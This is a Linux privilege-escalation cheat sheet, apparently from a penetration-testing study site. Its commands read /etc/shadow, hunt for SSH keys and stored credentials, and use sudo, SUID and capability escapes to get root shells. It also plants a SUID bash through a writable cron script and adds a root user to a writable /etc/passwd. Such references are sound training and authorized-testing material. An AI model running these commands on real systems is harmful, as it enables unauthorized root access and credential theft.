---
tool: Linux privilege escalation
slug: linux-privesc
kind: technique
stages: [post-compromise]
targets: [linux]
category: Local root on Linux
platforms: [linux]
services: []
ports: []
tags: [privilege-escalation, enumeration, sudo, suid, cron, capabilities, kernel, ssh-keys, writable-files, path, gtfobins]
attack: [T1548.001, T1068, T1053.003]
summary: The checks that turn a user shell into root: sudo rights, SUID binaries, cron jobs, capabilities, writable files and PATH. Run the enumeration, then exploit the one good finding.
references:
  - GTFOBins | https://gtfobins.github.io/
  - HackTricks Linux privesc | https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html
---

## Enumerate the environment

Enumeration is the whole game: the exploit is usually just the one misconfiguration the enumeration turned up. Run [linPEAS](/cpts/#tool-peass) to sweep everything and read the red/yellow first, but know the manual checks too — a tool that fails to land, or a nuance it misses, is common. Work top to bottom and note everything down.

### Orient (the first thirty seconds)

```bash
whoami; id; hostname                 # who am I, my groups, and what does the name hint at
sudo -l                              # can I run anything as root? often the fastest win -> sudo su
ip a; route -n; arp -a               # my subnet, other reachable networks, hosts recently contacted
cat /etc/resolv.conf                 # an internal DNS server = a starting point into Active Directory
```

### System, kernel and PATH

```bash
cat /etc/os-release                  # distro + version -> available tooling and public exploits
uname -a                             # kernel version -> known kernel exploits (can crash a box: use with care)
echo $PATH                           # a writable or relative entry here can be hijacked (see Common wins)
env                                  # secrets sometimes sit straight in environment variables
cat /etc/shells                      # valid login shells; note tmux/screen and flag outdated ones
```

### Users, groups and hashes

```bash
cat /etc/passwd                      # every account; a hash in field 2 (not "x") is crackable offline
grep 'sh$' /etc/passwd               # who actually has a login shell
cat /etc/group; getent group sudo    # group membership — look at sudo, adm, docker, lxd, disk
cat /etc/shadow                      # if readable: all password hashes -> crack offline
```

Identify a hash by its prefix before cracking: `$1$` MD5crypt, `$5$` SHA-256, `$6$` SHA-512, `$2a$` bcrypt, `$7$` scrypt, `$y$` yescrypt, `$argon2$` Argon2.

### Homes, SSH keys, history and configs

```bash
ls -la /home/*                       # are other users' home directories readable?
find / -name '.bash_history' 2>/dev/null -exec ls -l {} \;   # passwords typed as args, git, cron hints
ls -la ~/.ssh; find / -name 'id_*' 2>/dev/null               # private keys -> SSH to this or other hosts
grep -rniE 'password|passwd|cred|secret|api[_-]?key' /etc /var/www /opt /home 2>/dev/null  # creds in configs
```

Reuse any password you recover against **every** account (`su - user`) — password re-use is rife.

### Processes, services and jobs

```bash
ps aux | grep root                   # services running AS ROOT are the high-value targets
ps au                                # terminal-attached processes: who else is logged in, doing what
cat /etc/crontab; ls -la /etc/cron.* /etc/cron.d 2>/dev/null   # scheduled jobs (see the cron angle below)
```

### Drives, mounts and the wider filesystem

```bash
lsblk; df -h                         # block devices and mounted filesystems
mount; cat /etc/fstab                # what's mounted + the config; grep fstab for credentials
find / -type f -name '.*' 2>/dev/null                  # hidden files anywhere on disk
ls -la /tmp /var/tmp /dev/shm                          # world-writable scratch space, sometimes loot
```

An **unmounted** filesystem in `fstab` you could mount as root, or sensitive data on an extra drive, is a classic lead.

### Defences in place

Before making noise, note what is watching: `ufw`/`iptables`, AppArmor, SELinux, Fail2ban, Snort, Exec Shield. You often cannot read their config as a low-priv user, but knowing they exist saves wasted effort.

### Writable files and directories (the bridge to exploitation)

```bash
find / -path /proc -prune -o -type d -perm -o+w 2>/dev/null   # world-writable DIRS: tool drops, cron targets
find / -path /proc -prune -o -type f -perm -o+w 2>/dev/null   # world-writable FILES: a script root runs?
```

A world-writable script that a root cron job executes, or a writable `/etc/passwd`, is a direct path to root — see **Common wins**.

## Common wins

```bash
# sudo entry with a GTFOBins escape
sudo -l            # e.g. (root) NOPASSWD: /usr/bin/find
sudo find . -exec /bin/sh \; -quit
# SUID GTFOBins binary
/usr/bin/base64 /etc/shadow | base64 -d   # read as root via a SUID base64
# Writable cron script that runs as root
echo 'cp /bin/bash /tmp/rb; chmod 4777 /tmp/rb' >> /path/writable.sh
# PATH hijack: a script calls a binary by name, and you control an earlier PATH dir
# Writable /etc/passwd: add a root user with a known password
openssl passwd -1 -salt x pass            # -> put root:$1$...:0:0:/root:/bin/bash
```

## SUID/SGID and capabilities, in depth

The SUID bit runs a binary as its owner (often root); SGID does the same for the group. Enumerate both, plus file capabilities, and the custom or unusual ones are the promising leads, not the distro defaults (`passwd`, `ping`, `sudo`).

```bash
find / -perm -4000 -type f -exec ls -la {} \; 2>/dev/null   # SUID, with detail
find / -perm -2000 -type f -exec ls -la {} \; 2>/dev/null   # SGID
find / -perm -u=s -o -perm -g=s -type f 2>/dev/null         # both in one sweep
getcap -r / 2>/dev/null                                     # file capabilities
```

Look each binary up on GTFOBins for the SUID escape, and keep the `-p` flag so the shell holds the elevated UID:

```bash
/usr/bin/find . -exec /bin/sh -p \; -quit        # SUID find -> root shell (-p!)
./suidbash -p                                     # SUID bash
cp --no-preserve=mode ... # write primitive via SUID cp
```

Capabilities are root's powers split into units a binary can hold without full SUID. `cap_setuid+ep` on an interpreter is instant root; `cap_dac_read_search+ep` reads any file (e.g. `/etc/shadow`); `cap_dac_override+ep` writes any file.

```bash
/usr/bin/python3 -c 'import os;os.setuid(0);os.system("/bin/sh")'   # cap_setuid+ep
```

GTFOBins has the full capability, SUID and sudo reference tables.

## Notes

Always check [GTFOBins](https://gtfobins.github.io/) for a sudo or SUID binary you find: it lists the exact escape. Prefer a config win (sudo, cron, SUID, capability) over a kernel exploit, which can crash the box. Confirm you are root (`id`) and note the exact path for the report.
